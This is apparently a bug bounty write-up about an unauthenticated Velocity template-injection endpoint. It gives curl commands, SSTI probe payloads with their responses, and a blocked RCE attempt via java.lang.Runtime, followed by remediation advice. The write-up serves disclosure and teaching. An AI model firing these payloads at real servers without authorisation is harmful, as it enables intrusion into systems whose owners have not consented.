# Server-Side Template Injection via Apache Velocity Engine, Unauthenticated Access

- **Source URL:** https://medium.com/@betigetin/server-side-template-injection-via-apache-velocity-engine-unauthenticated-access-5bc1129bff19?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@betigetin
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15030 (id 15030)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
**Rewarded: €€€**

### Background

Not every critical vulnerability requires authentication. This one required nothing more than visiting a webpage. The target was a marketing platform running an Apache Velocity template engine on the backend, with a service endpoint that accepted raw templates directly from the client and evaluated them server-side. No login, no token, no prior access needed.

### The Vulnerable Endpoint

During recon I identified a POST endpoint at:

/velocitycachegatewayservice/resolve

The endpoint accepted a JSON body with a script field and a context object. The script field contained a Velocity template string, and the server evaluated it. The context object was entirely attacker-controlled and its values were injected into the template at render time.

What made this particularly notable was the access requirement: a valid session was obtained simply by visiting the platform homepage. No credentials. No registration. Just an anonymous session cookie from a GET request.

export JSID=$(curl -si https://\[redacted\]/marcapo\_platform/de/home.mhtm \

| grep -i 'set-cookie' | grep -oP 'JSESSIONID=\K\[^;\]+')

That was the only setup required before hitting the endpoint.

### Confirming Template Execution

I ran a series of progressively specific payloads to confirm what the engine was capable of.

**Arithmetic execution (the classic SSTI canary):**

curl -s -X POST https://\[redacted\]/velocitycachegatewayservice/resolve \

-H 'Content-Type: application/json' \

-H "Cookie: JSESSIONID=$JSID; module-session-id=$MSID" \

-d '{"script":"#set($x=7\*7)RESULT:${x}","context":{}}'

Response: RESULT:49

The server evaluated the expression. This is the standard confirmation that server-side template execution is happening and not just string interpolation.

**Java String method execution:**

`-d '{"script":"#set($s=\"hello\")${s.toUpperCase()}","context":{}}'`
Response: HELLO

This confirmed the engine was Apache Velocity running on a Java runtime, not a JavaScript port. String.toUpperCase() is a Java method.

**Foreach loop execution:**

`-d '{"script":"#foreach($i in [1..5])${i}#end","context":{}}'`
Response: 12345

Velocity directives, including control flow, executed without restriction.

**Java List method execution:**

`-d '{"script":"#set($a=[1,2,3])${a.size()}","context":{}}'`
Response: 3

List.size() confirmed full Java method invocation on attacker-supplied objects.

**Attacker-controlled context injection:**

`-d '{"script":"URL=${shopUrl}","context":{"shopUrl":"https://attacker.example.com"}}'`
Response: URL=https://attacker.example.com

The context object was entirely attacker-controlled. Any value passed in was injected into the template and rendered server-side.

### What Was Blocked

I also tested for direct RCE via Java class access:

`-d '{"script":"#set($rt=$class.forName(\"java.lang.Runtime\"))${rt}","context":{}}'`
This was blocked. Velocity’s SecureUberspector was active and prevented $class.forName() from resolving, which is the standard mitigation against direct runtime execution via SSTI in Velocity.

This is an important distinction: direct RCE was not achievable with this configuration. However, the design itself is the problem. The endpoint accepted raw, attacker-supplied templates and evaluated them on the server. Any future misconfiguration of the security manager, or a Velocity bypass payload that circumvents SecureUberspector, achieves full RCE with no additional access requirement, because authentication is not needed to reach the endpoint in the first place.

### Why This Still Qualifies as a Serious Finding

The SSTI vulnerability class is severity-rated based on what the template engine exposes, not just what an attacker can do in the current configuration. The root design issue here is that the client controls the template text. That should never happen on a server-side evaluation endpoint, regardless of what sandbox is in place.

The confirmed impact without any bypass:

- Arbitrary Velocity 2.x directive execution by any anonymous visitor.
- Full Java String and List method invocation on attacker-supplied objects.
- Complete attacker control over the template context, allowing arbitrary value injection into server-side rendering.

### Remediation

The fix I recommended, and which the team implemented, was straightforward: remove client-controlled template text entirely. The correct architecture is:

- Store all approved templates server-side, keyed by an ID.
- The client sends {"templateId": "shop\_banner", "context": {...}}.
- The server resolves the template internally and never accepts raw template strings from the client.

As a secondary control, the endpoint should require an authenticated session rather than accepting anonymous visitors.

### Takeaway

SSTI is one of those vulnerability classes where the first question to ask is not “can I get RCE right now” but “is the server evaluating something I fully control.” If the answer is yes, the finding is valid regardless of what sandbox is active. Sandboxes get bypassed; architecture does not change unless someone reports the problem.

The other thing worth noting here is the anonymous access surface. Endpoints that perform server-side computation of any kind should require authentication. An unauthenticated SSTI endpoint, even one with RCE mitigated, is a significantly worse position than an authenticated one with the same sandbox.
